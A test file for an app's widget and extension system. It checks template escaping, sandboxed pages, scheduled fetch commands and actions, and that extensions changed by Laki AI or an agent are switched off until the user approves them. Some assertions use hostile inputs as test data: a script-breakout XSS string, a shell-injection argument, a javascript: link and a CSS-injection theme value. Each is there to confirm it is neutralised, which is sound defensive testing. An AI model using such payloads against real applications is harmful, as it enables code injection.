import assert from 'node:assert/strict'
import { existsSync, mkdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { test } from 'node:test'
import { pageOf } from '../src/shared/widgetPage.ts'
import { ago, hasFull, hasScript, render, sayOf, spark, viewOf } from '../src/shared/widget.ts'
import { fixtureWidgets, fresh, type Rig, shared, until } from './helpers.ts'

const world = shared() // one daemon for this file's tests (helpers.ts shared)

test('widget toasts and modals: sayOf keeps what the app can show', () => {
  assert.equal(sayOf(null), null)
  assert.equal(sayOf({ toast: '  ' }), null, 'nothing to show')
  assert.deepEqual(sayOf({ toast: 'hi', modal: { text: 'x' } }), { toast: 'hi', modal: { title: '', text: 'x', buttons: [{ label: 'OK', style: 'primary' }] } }, 'no buttons: OK')
  const m = sayOf({ modal: { title: 'T', buttons: [...Array(8)].map((_, i) => ({ label: `b${i}`, open: i ? 'laki://ws/a' : 'file:///etc', primary: 'yes' })) } })!.modal!
  assert.equal(m.buttons.length, 6, 'six at most')
  assert.deepEqual(m.buttons.slice(0, 2), [{ label: 'b0' }, { label: 'b1', open: 'laki://ws/a' }])
  assert.equal(sayOf({ modal: { title: 'T', buttons: [{ label: 'Go', run: 'open', arg: 42 }] } })!.modal!.buttons[0].arg, '42', 'a number as its text')
  // a rich one: an id, a kit element over its own data, a size, styles and when a button closes it
  const ui = { type: 'table', each: 'rows', columns: [{ value: '{{n}}' }] }
  assert.deepEqual(sayOf({ modal: { id: 'deploy', ui, data: { rows: [{ n: 1 }] }, size: 'l', buttons: [{ label: 'A', style: 'danger', close: false }, { label: 'B', run: 'go', close: 'done' }, { label: 'C', style: 'loud', close: 'yes' }] } }), { modal: { id: 'deploy', title: '', ui, data: { rows: [{ n: 1 }] }, size: 'l', buttons: [{ label: 'A', style: 'danger', close: false }, { label: 'B', run: 'go', close: 'done' }, { label: 'C' }] } })
  assert.equal(sayOf({ modal: { title: 'T', ui: { rows: [] }, data: 1, size: 'xl' } })!.modal!.ui, undefined, 'a ui without a type: dropped, and its data and an unknown size with it')
  assert.deepEqual(sayOf({ modal: { title: 'T', ui: { type: 'stat', big: 'x'.repeat(70_000) } } }), { modal: { title: 'T', buttons: [{ label: 'OK', style: 'primary' }] } }, 'a ui over 64 KB: dropped')
  assert.deepEqual(sayOf({ modal: { title: 'T', buttons: [] } })!.modal!.buttons, [], '[]: no buttons, the ✕ only')
  assert.equal(sayOf({ modal: { ui: { type: 'stat', value: '1' } } })!.modal!.title, '', 'a ui alone is a dialog')
  assert.deepEqual(sayOf({ close: true }), { close: true })
  assert.deepEqual(sayOf({ close: 'deploy', modal: { id: 'next', title: 'Next' } }), { close: 'deploy', modal: { id: 'next', title: 'Next', buttons: [{ label: 'OK', style: 'primary' }] } }, 'a close and a modal together')
  assert.equal(sayOf({ close: false }), null)
  assert.match(pageOf('', {}), /toast: text => say/)
  assert.match(pageOf('', {}), /close: id => say\(\{ laki: 'say', close: id === undefined \? true : String\(id\) \}\)/)
})

test('widget templates: values escaped, each, if, unless, helpers, views', () => {
  const ctx = { data: { prs: [{ n: 1, t: '<b>a</b>' }, { n: 2, t: 'b & c' }], none: [], who: { name: 'x' } }, config: { repo: 'o/r' }, at: 0 }
  assert.equal(render('{{config.repo}} {{ data.who.name }} {{data.prs.length}}', ctx), 'o/r x 2')
  assert.equal(render('{{#each data.prs}}[{{@index}}:{{n}} {{t}} {{config.repo}}]{{/each}}', ctx), '[0:1 &lt;b&gt;a&lt;/b&gt; o/r][1:2 b &amp; c o/r]')
  assert.equal(render('{{#each data.none}}x{{else}}none{{/each}}', ctx), 'none')
  assert.equal(render('{{#if data.none}}y{{else}}n{{/if}}{{#unless data.prs}}u{{/unless}}{{#if at}}a{{/if}}', ctx), 'n')
  assert.equal(render('{{#each data.prs}}{{#if n}}{{this.n}}{{/if}}{{/each}}', ctx), '12')
  assert.equal(render('{{missing.deep.path}}|{{constructor}}|{{data.prs.toString}}', ctx), '||', 'only own fields')
  assert.equal(render('{{date d}}', { d: '2026-09-02T10:00:00Z' }), 'Sep 2, 2026')
  assert.equal(ago(Date.now() - 3 * 3600_000), '3 hours ago')
  assert.match(render('{{spark h}}', { h: [3, 5, 4] }), /^<svg class="spark".*points="0.0,28.0 50.0,2.0 100.0,15.0"/)
  assert.equal(spark(['x']), '')
  assert.throws(() => render('{{#each a}}x', {}), /isn't closed/)
  assert.throws(() => render('{{#if a}}x{{/each}}', {}), /doesn't close/)
  assert.throws(() => render('{{#foo a}}x{{/foo}}', {}), /no block/)

  const html = '<style>s</style><template preview>P</template>\n<template full>F</template>'
  assert.equal(viewOf(html, false), '<style>s</style>\nP')
  assert.equal(viewOf(html, true), '<style>s</style>\nF')
  assert.equal(viewOf('<template preview>P</template>', true), undefined, 'no full view')
  assert.equal(viewOf('just this', false), 'just this')
  const nested = '<template full><template id="row"><tr></tr></template><table></table><script>x</script></template><template preview>P</template>'
  assert.equal(viewOf(nested, true), '<template id="row"><tr></tr></template><table></table><script>x</script>')
  assert.equal(viewOf(nested, false), 'P')
  assert.equal(viewOf('<template preview>open', false), 'open', 'unclosed: to the end')
  assert.ok(hasFull(html) && !hasFull('<template preview>P</template>'))
  assert.ok(hasScript('<script>x</script>') && !hasScript('<b>scripts</b>'))

  // a JS page: its data can't end the script; theme values can't end the style
  const page = pageOf('<p>hi</p>', { data: { t: '</script><script>alert(1)</script>' } }, { '--accent': '#fff', '--x': 'red} body{color:red', 'bad key': '1', 'color-scheme': 'dark' })
  assert.doesNotMatch(page, /<\/script><script>alert/)
  assert.match(page, /:root \{ --accent: #fff; color-scheme: dark; \}/)
  assert.doesNotMatch(page, /--x|bad key/)
})

// a widget in Laki's own folder: widget.json, widget.html and any other file
function widget(rig: Rig, id: string, json: object, html = '{{data}}', files: Record<string, string> = {}) {
  const d = join(rig.data, 'widgets', id)
  mkdirSync(d, { recursive: true })
  writeFileSync(join(d, 'widget.json'), JSON.stringify(json))
  writeFileSync(join(d, 'widget.html'), html)
  for (const [f, t] of Object.entries(files)) writeFileSync(join(d, f), t)
  return d
}
const find = async (rig: Rig, id: string) => ((await rig.rpc('state')).widgets ?? []).find((w: any) => w.id === id)

test('widgets: found in folders, fetched on schedule into storage, rendered, set, reloaded', async t => {
  const rig = await world(t)
  // a folder of yours (Settings' extension folders): listed, off
  const fx = await fixtureWidgets(rig)
  let v = await rig.rpc('state')
  const prs = v.widgets.find((w: any) => w.id === 'my-prs')
  assert.ok(prs && !prs.on && prs.full && prs.every === 5)
  assert.deepEqual(prs.config, { repo: '', author: '@me', label1: '', label2: '', label3: '', only: '', hide: '' })
  assert.deepEqual(
    prs.options.map((o: any) => [o.key, o.type, o.label]),
    [
      ['repo', 'text', 'Repo'],
      ['author', 'text', 'Author'],
      ['label1', 'text', 'Count label 1'],
      ['label2', 'text', 'Count label 2'],
      ['label3', 'text', 'Count label 3'],
      ['only', 'list', 'Only with labels'],
      ['hide', 'list', 'Hide with labels'],
    ],
  )
  assert.deepEqual(prs.size, [4, 1])
  assert.equal(prs.view, 'l')
  assert.equal(v.widgetHome, join(rig.data, 'widgets'))

  widget(
    rig,
    'hello',
    { name: 'Hello', size: [5, 0], every: 2, config: { who: 'world', bad_key: 'x' }, fetch: 'echo "{\\"who\\": \\"$WIDGET_WHO\\", \\"n\\": $(date +%s)}"' },
    '<style>.x{}</style><template preview>hi {{data.who}}</template><template full>{{config.who}} full</template>',
  )
  assert.equal(await find(rig, 'hello'), undefined, 'not before a reload')
  await rig.rpc('widgetReload')
  assert.equal((await find(rig, 'hello')).on, false, 'every extension starts off')
  await rig.rpc('widgetSet', { id: 'hello', on: true })
  let w = await until(() => find(rig, 'hello').then(w => w?.at && w), 'the first fetch')
  assert.equal(w.on, true)
  assert.deepEqual(w.size, [4, 1], 'clamped to the grid')
  assert.equal(w.error, undefined)
  assert.equal(await rig.rpc('widgetRender', { id: 'hello' }), '<style>.x{}</style>hi world')
  assert.equal(await rig.rpc('widgetRender', { id: 'hello', full: true }), '<style>.x{}</style>world full')
  const store = JSON.parse(readFileSync(join(rig.data, 'widget-data', 'hello.json'), 'utf8'))
  assert.equal(store.data.who, 'world')

  // config: kept in its storage, given to the fetch, which runs again; a value is escaped where it's shown
  await rig.rpc('widgetSet', { id: 'hello', config: { who: '<i>you</i>', nope: 'x' }, size: [2, 2], every: 0 })
  w = await until(() => find(rig, 'hello').then(w => !w.running && w.config.who === '<i>you</i>' && w), 'set')
  assert.deepEqual(w.config, { who: '<i>you</i>', bad_key: 'x' })
  assert.deepEqual(w.size, [2, 2])
  assert.equal(w.every, 1, 'at least a minute')
  await until(async () => (await rig.rpc('widgetRender', { id: 'hello' })).includes('&lt;i&gt;you&lt;/i&gt;'), 'refetched with the new config')

  // the schedule: only while the app is open; not due yet, then due
  const at = (await find(rig, 'hello')).at
  await rig.rpc('widgetTick', { now: at + 61_000 })
  assert.equal((await find(rig, 'hello')).at, at, 'no app: no fetch')
  const app = await rig.connect()
  t.after(() => app.ws.close())
  await rig.rpc('widgetTick', { now: at + 30_000 })
  assert.equal((await find(rig, 'hello')).at, at)
  await app.call('view', { tab: null, focused: false, shown: false }) // the window closed: only hidden
  await rig.rpc('widgetTick', { now: at + 61_000 })
  assert.equal((await find(rig, 'hello')).at, at, 'a hidden window: no fetch')
  await app.call('view', { tab: null, focused: true, shown: true }) // shown again (it ticks then too, at the real time)
  await rig.rpc('widgetTick', { now: at + 61_000 })
  await until(() => find(rig, 'hello').then(w => w.at > at), 'a due fetch')

  // a failing fetch keeps the last data and says why; off: no more fetches
  writeFileSync(join(rig.data, 'widgets', 'hello', 'widget.json'), JSON.stringify({ name: 'Hello', fetch: 'echo oops >&2; exit 3', config: { who: '' } }))
  await rig.rpc('widgetReload')
  w = await until(() => find(rig, 'hello').then(w => w.error && w), 'the failure')
  assert.equal(w.error, 'oops')
  assert.match(await rig.rpc('widgetRender', { id: 'hello' }), /&lt;i&gt;you/, 'the last data stays')
  writeFileSync(join(rig.data, 'widgets', 'hello', 'widget.json'), JSON.stringify({ fetch: 'echo not json' }))
  await rig.rpc('widgetReload')
  await until(() => find(rig, 'hello').then(w => w.error === 'fetch printed no JSON: not json'), 'no JSON')
  await rig.rpc('widgetSet', { id: 'hello', on: false })
  const off = (await find(rig, 'hello')).at
  await rig.rpc('widgetTick', { now: Date.now() + 86_400_000 })
  assert.equal((await find(rig, 'hello')).at, off)

  // another folder, from Settings: a folder of widgets, or a widget's own; Laki's own wins an id
  const extra = join(rig.home, 'more')
  mkdirSync(join(extra, 'one'), { recursive: true })
  writeFileSync(join(extra, 'one', 'widget.json'), '{"name":"One"}')
  writeFileSync(join(extra, 'one', 'widget.html'), 'one')
  await rig.rpc('settingsSet', { widgetDirs: ['', fx, ` ${extra} `] })
  v = await rig.rpc('state')
  assert.deepEqual(
    v.widgets.map((w: any) => [w.id, w.every]),
    [
      ['hello', 1],
      ['links', undefined],
      ['my-prs', 5],
      ['one', undefined],
    ],
  )
  await assert.rejects(rig.rpc('widgetRender', { id: 'nope' }), /no widget nope/)

  const r = await rig.cli('widget', 'ls')
  assert.match(r.out, /^hello {2}off/m)
  assert.equal((await rig.cli('widget', 'render', 'one')).out.trim(), 'one')

  // its folder, in an app
  await rig.rpc('openIn', { widget: 'one', app: 'finder' })
  assert.match(readFileSync(rig.env.FAKE_LOG, 'utf8'), new RegExp(`open ${join(extra, 'one')}$`, 'm'))
})

test('widgets: typed settings, the size of the full view', async t => {
  const rig = await world(t)
  widget(
    rig,
    'typed',
    {
      name: 'Typed',
      view: 's',
      config: {
        repo: { label: 'Repo', hint: 'owner/name' },
        flag: { type: 'bool', default: true },
        n: 3,
        tags: { type: 'list', default: ['a', 'b'] },
        pick: { type: 'choice', choices: ['x', 'y'], default: 'y' },
        loose: false,
      },
      fetch: 'printf \'{"env": "%s|%s|%s|%s|%s"}\' "$WIDGET_FLAG" "$WIDGET_N" "$WIDGET_TAGS" "$WIDGET_PICK" "$WIDGET_LOOSE"',
    },
    '{{#if config.flag}}on{{/if}} {{config.tags.length}} {{config.n}} {{#unless config.loose}}tight{{/unless}} [{{data.env}}]',
  )
  await rig.rpc('widgetReload')
  await rig.rpc('widgetSet', { id: 'typed', on: true })
  let w = await until(() => find(rig, 'typed').then(w => w?.at && !w.running && w), 'fetched')
  assert.deepEqual(w.config, { repo: '', flag: '1', n: '3', tags: 'a,b', pick: 'y', loose: '' })
  assert.deepEqual(
    w.options.map((o: any) => [o.key, o.type]),
    [
      ['repo', 'text'],
      ['flag', 'bool'],
      ['n', 'number'],
      ['tags', 'list'],
      ['pick', 'choice'],
      ['loose', 'bool'],
    ],
  )
  assert.deepEqual(w.options[0], { key: 'repo', type: 'text', label: 'Repo', hint: 'owner/name' })
  assert.deepEqual(w.options[4].choices, ['x', 'y'])
  assert.equal(w.view, 's')
  assert.equal(await rig.rpc('widgetRender', { id: 'typed' }), 'on 2 3 tight [1|3|a,b|y|]', 'typed for the page, text for the fetch')

  // set: each made what its kind takes
  await rig.rpc('widgetSet', { id: 'typed', config: { flag: '', n: 'many', tags: ' c ,\n d ,, ', pick: 'z', loose: 'true' }, view: 'l' })
  w = await until(() => find(rig, 'typed').then(w => !w.running && w.config.tags === 'c,d' && w), 'set')
  assert.deepEqual(w.config, { repo: '', flag: '', n: '', tags: 'c,d', pick: 'x', loose: '1' })
  assert.equal(w.view, 'l')
  await until(async () => (await rig.rpc('widgetRender', { id: 'typed' })) === ' 2   [||c,d|x|1]', 'refetched')
  // settings changed while it fetches: fetched again with them
  await rig.rpc('widgetSet', { id: 'typed', config: { pick: 'y' } })
  await rig.rpc('widgetSet', { id: 'typed', config: { pick: 'x', tags: 'z, z' } })
  await until(async () => (await rig.rpc('widgetRender', { id: 'typed' })).endsWith('[||z|x|1]'), 'the last settings fetched')
  await rig.rpc('widgetSet', { id: 'typed', view: 'huge' })
  assert.equal((await find(rig, 'typed')).view, 's', "back to widget.json's")
})

test('widgets: a JS fetch script, a JS page served sandboxed, actions', async t => {
  const rig = await world(t)
  widget(
    rig,
    'js',
    { name: 'JS', script: 'fetch.mjs', config: { step: '2' }, actions: { say: 'echo "got $WIDGET_ARG" > said.txt; echo said it', ls: '"$LAKI_CLI" ls --json | head -c 1', fail: 'exit 1', logged: `echo working; echo '{"toast":"after a log line"}'`, tell: `echo '{"toast":"started","modal":{"title":"Done","buttons":[{"label":"Bad","open":"javascript:alert(1)"},{"label":"Again","run":"say","arg":"x"}]}}'`, shut: `echo '{"close":"deploy"}'` } },
    '<template preview><b id="n"></b><script>document.getElementById("n").textContent = laki.data.n</script></template>',
    { 'fetch.mjs': 'export default ({ config, last }) => ({ n: (last?.n ?? 0) + Number(config.step), end: "</script>" })' },
  )
  await rig.rpc('widgetReload')
  await rig.rpc('widgetSet', { id: 'js', on: true })
  await until(() => find(rig, 'js').then(w => w?.at), 'the first run')
  await rig.rpc('widgetRun', { id: 'js' })
  const w = await find(rig, 'js')
  assert.equal(w.js, true)
  assert.equal(w.error, undefined)

  // its page: only with the key, sandboxed, no requests out
  const { port } = rig.info()
  const v = await rig.rpc('state')
  let res = await fetch(`http://127.0.0.1:${port}/widget/js?key=nope`)
  assert.equal(res.status, 401)
  const jsKey = v.widgets.find((x: any) => x.id === 'js').key // its own key
  res = await fetch(`http://127.0.0.1:${port}/widget/js?key=${jsKey}&theme=${encodeURIComponent('{"--accent":"#123456"}')}`)
  assert.equal(res.status, 200)
  assert.match(res.headers.get('content-security-policy') ?? '', /^sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; font-src data:$/)
  assert.equal((await fetch(`http://127.0.0.1:${port}/widget/js?key=${'é'.repeat(32)}`)).status, 401, 'a key of other bytes')
  const page = await res.text()
  assert.match(page, /"n":4/, 'its default export got the last data')
  assert.match(page, /--accent: #123456;/)
  assert.doesNotMatch(page, /"<\/script>"/)
  assert.equal((await fetch(`http://127.0.0.1:${port}/widget/js?key=${jsKey}&full=1`)).status, 404, 'no full view')

  // actions: the arg as $WIDGET_ARG, never in the command; the laki CLI as $LAKI_CLI
  const arg = `x'; touch hacked; echo '`
  assert.deepEqual(await rig.rpc('widgetAction', { id: 'js', action: 'say', arg }), { ok: true, out: 'said it' })
  const dir = join(rig.data, 'widgets', 'js')
  assert.equal(readFileSync(join(dir, 'said.txt'), 'utf8'), `got ${arg}\n`)
  assert.ok(!existsSync(join(dir, 'hacked')))
  assert.deepEqual(await rig.rpc('widgetAction', { id: 'js', action: 'ls' }), { ok: true, out: '{' })
  assert.equal((await rig.rpc('widgetAction', { id: 'js', action: 'fail' })).ok, false)
  // what an action prints as JSON with toast or modal: what the app shows, links only http(s), mailto, laki://
  assert.deepEqual(await rig.rpc('widgetAction', { id: 'js', action: 'logged' }), { ok: true, toast: 'after a log line' }, 'JSON on the last line')
  assert.equal((await rig.cli('widget', 'action', 'js', 'logged')).out.trim(), 'after a log line', 'the CLI says what the app would')
  assert.deepEqual(await rig.rpc('widgetAction', { id: 'js', action: 'tell' }), { ok: true, toast: 'started', modal: { title: 'Done', buttons: [{ label: 'Bad' }, { label: 'Again', run: 'say', arg: 'x' }] } })
  assert.deepEqual(await rig.rpc('widgetAction', { id: 'js', action: 'shut' }), { ok: true, close: 'deploy' }, 'a close alone')
  assert.match((await rig.rpc('widgetAction', { id: 'js', action: 'constructor' })).error, /has no action constructor/)

  // a script that throws: its message, not node's trailer
  await until(() => find(rig, 'js').then(w => !w.running), 'the fetch after the actions')
  writeFileSync(join(dir, 'fetch.mjs'), 'export default () => { throw new Error("Set Repo in Settings") }')
  assert.deepEqual(await rig.rpc('widgetRun', { id: 'js' }), { ok: false, error: 'Set Repo in Settings' })
  writeFileSync(join(dir, 'fetch.mjs'), 'export default () => { null.x }')
  assert.match((await rig.rpc('widgetRun', { id: 'js' })).error, /^Cannot read properties of null/)
})

test('widget fixtures: My PRs, Links', async t => {
  const rig = await world(t)
  await fixtureWidgets(rig)
  mkdirSync(rig.env.FAKE_GH, { recursive: true })
  const pr = (number: number, login: string, mergeable: string, o: object = {}) => ({
    number,
    title: `PR ${number}`,
    url: `https://github.com/o/r/pull/${number}`,
    author: { login },
    createdAt: '2026-09-02T10:00:00Z',
    isDraft: false,
    labels: [{ name: 'bug', color: 'd73a4a', id: 'x' }],
    reviewDecision: 'REVIEW_REQUIRED',
    mergeable,
    statusCheckRollup: [{ __typename: 'CheckRun', status: 'COMPLETED', conclusion: 'SUCCESS' }],
    ...o,
  })
  writeFileSync(
    join(rig.env.FAKE_GH, 'prlist.json'),
    JSON.stringify([
      pr(1, 'alice', 'CONFLICTING', { reviewDecision: 'APPROVED', statusCheckRollup: [{ state: 'FAILURE' }, { conclusion: 'SUCCESS' }] }),
      pr(2, 'bob', 'MERGEABLE', { statusCheckRollup: [{ status: 'IN_PROGRESS', conclusion: '' }] }),
      pr(3, 'carol', 'MERGEABLE', { isDraft: true, statusCheckRollup: [] }),
    ]),
  )
  // no repo: says so
  const turned = await rig.rpc('widgetSet', { id: 'my-prs', on: true })
  assert.deepEqual(turned.missing, ['repo'], 'Repo is required: the app opens it there, its cell says Set Repo')
  assert.equal(turned.options.find((o: any) => o.key === 'repo').required, true)
  assert.match((await until(() => find(rig, 'my-prs').then(w => !w.running && w.error && w), 'no repo')).error, /Set Repo \(owner\/name\) in Settings › Extensions › My PRs/)
  const mine = async (config: object) => {
    await rig.rpc('widgetSet', { id: 'my-prs', config })
    await until(() => find(rig, 'my-prs').then(w => !w.running), 'refetched')
    const r = await rig.rpc('widgetRun', { id: 'my-prs' })
    assert.ok(r.ok, r.error)
    const d = JSON.parse(readFileSync(join(rig.data, 'widget-data', 'my-prs.json'), 'utf8')).data
    return { stats: Object.fromEntries(d.stats.map((x: any) => [x.name, x.n])), groups: d.groups.map((g: any) => [g.name, g.prs.map((p: any) => p.number)]), d }
  }
  let my = await mine({ repo: 'https://github.com/o/r/' }) // a link works too
  assert.equal((await find(rig, 'my-prs')).missing, undefined, 'set: nothing missing')
  assert.match(readFileSync(rig.env.FAKE_LOG, 'utf8'), /gh pr list --repo o\/r --author @me --state open/)
  // the counts, and each PR in the group of what it needs most
  assert.deepEqual(my.stats, { open: 3, drafts: 1, conflicts: 1 })
  assert.deepEqual(my.groups, [['Conflicts', [1]], ['In review', [2]], ['Drafts', [3]]])
  assert.deepEqual(my.d.groups[0].prs[0], { number: 1, title: 'PR 1', url: 'https://github.com/o/r/pull/1', createdAt: '2026-09-02T10:00:00Z', draft: false, author: 'alice', labels: [{ name: 'bug', color: 'd73a4a' }], ci: 'failing', approved: true, changes: false, conflict: true, group: 'conflict' })
  const tile = await rig.rpc('widgetRender', { id: 'my-prs' })
  assert.match(tile, /<div class="k-stat" title="3 open"><div class="k-v">3<\/div><div class="k-l">open<\/div>/)
  assert.match(tile, /<div class="k-stat t-bad" title="1 conflicts"><div class="k-v">1<\/div><div class="k-l">conflicts<\/div>/)
  const full = await rig.rpc('widgetRender', { id: 'my-prs', full: true })
  assert.match(full, /<div class="k-sh">Conflicts<span class="k-sub">1<\/span>/)
  assert.match(full, /data-open="https:\/\/github.com\/o\/r\/pull\/1"><img class="k-av" src="https:\/\/avatars.githubusercontent.com\/alice\?s=40" alt=""><div class="k-main"><div class="k-title ">#1 PR 1<\/div>/, 'a row: its avatar, opens the PR')
  assert.doesNotMatch(full.split('#1 PR 1')[1].split('data-row')[0], />conflict</, 'its group says conflicts: no tag (a draft gets one)')
  assert.match(full, /border-color:#d73a4a">bug</)
  assert.match(full, /<span class="t-bad">failing<\/span>/)
  assert.match(full, /<span class="t-good">✓ approved<\/span>/)
  assert.match(full, /opened Sep 2, 2026/)
  assert.match(full, /data-open="https:\/\/github.com\/o\/r\/pull\/1"><span>Open<\/span>/, 'an Open button')
  // up to 3 labels counted, any case, with their color
  my = await mine({ label1: ' BUG ', label3: 'docs' })
  assert.deepEqual(my.d.stats.slice(3), [{ name: 'BUG', n: 3, color: 'd73a4a' }, { name: 'docs', n: 0, color: '' }])
  assert.match(await rig.rpc('widgetRender', { id: 'my-prs' }), /<div class="k-v">3<\/div><div class="k-l"><i class="k-dotc" style="background:#d73a4a"><\/i>BUG<\/div>/)
  // someone else's: their login (an @ before it is fine)
  await mine({ author: '@carol' })
  assert.match(readFileSync(rig.env.FAKE_LOG, 'utf8'), /gh pr list --repo o\/r --author carol --state open/)
  my = await mine({ author: '' }) // empty: you
  assert.equal(my.stats.open, 3)
  // labels: only with any of these, none of those
  assert.equal((await mine({ only: 'BUG,docs' })).stats.open, 3)
  assert.equal((await mine({ only: 'docs' })).stats.open, 0)
  assert.deepEqual((await mine({ only: '', hide: 'bug' })).groups, [])
  assert.match(await rig.rpc('widgetRender', { id: 'my-prs', full: true }), /No open PRs/)
  await mine({ hide: '' })

  const { port } = rig.info()
  // Links: no fetch, its chips from the settings
  const links = (await rig.rpc('state')).widgets.find((w: { id: string }) => w.id === 'links')
  assert.equal(links.every, undefined)
  await rig.rpc('widgetSet', { id: 'links', on: true, config: { links: 'Lunch: https://food.example/order,https://linear.app' } })
  assert.match(await (await fetch(`http://127.0.0.1:${port}/widget/links?key=${(await rig.rpc('state')).widgets.find((w: { id: string }) => w.id === 'links').key}`)).text(), /"links":\["Lunch: https:\/\/food.example\/order","https:\/\/linear.app"\]/)
})

test('widget sizes: half a cell down is kept (a thin line), other fractions round, Auto for a bar; Links is one', async t => {
  const rig = await world(t)
  await fixtureWidgets(rig)
  const links = async () => (await rig.rpc('state')).widgets.find((w: { id: string }) => w.id === 'links')
  assert.deepEqual((await links()).size, [4, 0.5], 'Links: a line across')
  await rig.rpc('widgetSet', { id: 'links', size: [2, 0.7] })
  assert.deepEqual((await links()).size, [2, 1])
  await rig.rpc('widgetSet', { id: 'links', size: [1, 0.5] })
  assert.deepEqual((await links()).size, [1, 0.5])
  await rig.rpc('widgetSet', { id: 'links', size: [9, 0] })
  assert.deepEqual((await links()).size, [4, 1], 'clamped to the grid')
  // Auto: in a bar as wide as it needs, its size kept for the sidebar; a size picked again drops it
  await rig.rpc('widgetSet', { id: 'links', fit: true })
  assert.deepEqual([(await links()).fit, (await links()).size], [true, [4, 1]])
  await rig.rpc('widgetSet', { id: 'links', size: [2, 1], fit: false })
  assert.equal((await links()).fit, undefined)
})

test('extensions Laki AI writes: in its own folder only, saved off (one on stays on; an agent’s change to what it runs turns it off), read back; never over another folder’s', async t => {
  const rig = await world(t)
  await fixtureWidgets(rig)
  const json = JSON.stringify({ name: 'NY clock', fetch: 'echo "{\\"t\\": 1}"', every: 1, sample: { t: 7 } })
  await assert.rejects(rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': JSON.stringify({ name: 'NY clock', fetch: 'date' }) } }), /a sample too/, 'a fetch without made-up data for its preview')
  await assert.rejects(rig.rpc('widgetWrite', { id: 'My Clock', files: { 'widget.json': json } }), /an id/)
  await assert.rejects(rig.rpc('widgetWrite', { id: 'ny', files: { '../x.sh': 'x' } }), /no folders/)
  await assert.rejects(rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.html': 'x' } }), /needs widget.json/)
  await assert.rejects(rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': '{nope' } }), /widget.json/)
  await assert.rejects(rig.rpc('widgetWrite', { id: 'my-prs', files: { 'widget.json': json } }), /my-prs is in .*: write a new one under another id/)
  const w = await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': json, 'widget.html': '<template preview>{{data.t}}</template>', 'fetch.sh': '#!/bin/sh\necho "{}"' } })
  assert.deepEqual([w.id, w.on, w.byAi, w.every], ['ny', false, true, 1], 'saved off')
  assert.equal(w.sample, true)
  assert.equal(await rig.rpc('widgetRender', { id: 'ny', sample: true }), '7', 'its preview: the sample, never fetched')
  assert.equal(await rig.rpc('widgetRender', { id: 'ny' }), '', 'live: nothing yet')
  const dir = join(rig.data, 'widgets', 'ny')
  assert.equal(readFileSync(join(dir, 'widget.html'), 'utf8'), '<template preview>{{data.t}}</template>')
  assert.ok(statSync(join(dir, 'fetch.sh')).mode & 0o100, 'a script with #! runs')
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.html': '<template preview>new</template>' } })
  assert.equal((await find(rig, 'ny')).on, true, 'a new look: still on (what it runs is the same)')
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': JSON.stringify({ ...JSON.parse(json), name: 'NY time', label: '{{t}}' }) } })
  assert.equal((await find(rig, 'ny')).on, true, 'its name and label too')
  await rig.rpc('widgetSet', { id: 'ny', net: true })
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'fetch.sh': '#!/bin/sh\necho "{\\"t\\": 2}"' }, by: 'ai', chat: 'widget:ny' })
  const nyStore = () => JSON.parse(readFileSync(join(rig.data, 'widget-data', 'ny.json'), 'utf8'))
  assert.deepEqual([nyStore().on, nyStore().net], [true, true], 'a script Laki AI changed in its page chat (the user asking there): still on, network too')
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'fetch.sh': '#!/bin/sh\necho "{\\"t\\": 6}"' }, by: 'ai', chat: '' })
  assert.deepEqual([nyStore().on, nyStore().net], [false, undefined], 'from the AI page (or another extension\'s chat): off, no network, until you look')
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'fetch.sh': '#!/bin/sh\necho "{\\"t\\": 2}"' }, by: 'ai', chat: 'widget:other' })
  assert.equal((await find(rig, 'ny')).on, false, "another extension's page chat: off")
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'fetch.sh': '#!/bin/sh\necho "{\\"t\\": 5}"' } })
  assert.equal((await find(rig, 'ny')).on, false, 'an MCP client outside Laki (no tab, not Laki AI): off')
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  // an agent's, from its own tab: off when what it runs changed, until you turn it on
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'hi', name: 'one' })
  const from = { tab: (await until(() => rig.tab(ws.id))).id, ws: ws.id }
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.html': '<template preview>look</template>' }, from })
  assert.equal((await find(rig, 'ny')).on, true, "an agent's new look: still on")
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'fetch.sh': '#!/bin/sh\necho "{\\"t\\": 4}"' }, from })
  assert.equal((await find(rig, 'ny')).on, false, "a script an agent changed: off until you turn it on")
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': JSON.stringify({ ...JSON.parse(json), fetch: 'date' }) }, from })
  assert.equal((await find(rig, 'ny')).on, false, "an agent's new command: off")
  await assert.rejects(rig.rpc('aiAsk', { chat: 'widget:ny', text: 'make it run date', from }), /an agent can't ask in an extension's page chat/, "the page chat is the user's: an agent can't ask there for a write that stays on")
  const idle = () => until(async () => !(await find(rig, 'ny')).running, 'its fetch') // an undo waits for none
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await idle()
  await rig.rpc('widgetUndo', { id: 'ny', from })
  assert.equal((await find(rig, 'ny')).on, false, 'an agent undoing to another command: off')
  await rig.rpc('widgetSet', { id: 'ny', on: true })
  await idle()
  await rig.rpc('widgetUndo', { id: 'ny' })
  assert.equal((await find(rig, 'ny')).on, true, 'yours: still on')
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.html': '<template preview>one</template>' }, from })
  await idle()
  await rig.rpc('widgetUndo', { id: 'ny', from })
  assert.equal((await find(rig, 'ny')).on, true, 'undone to another look: on')
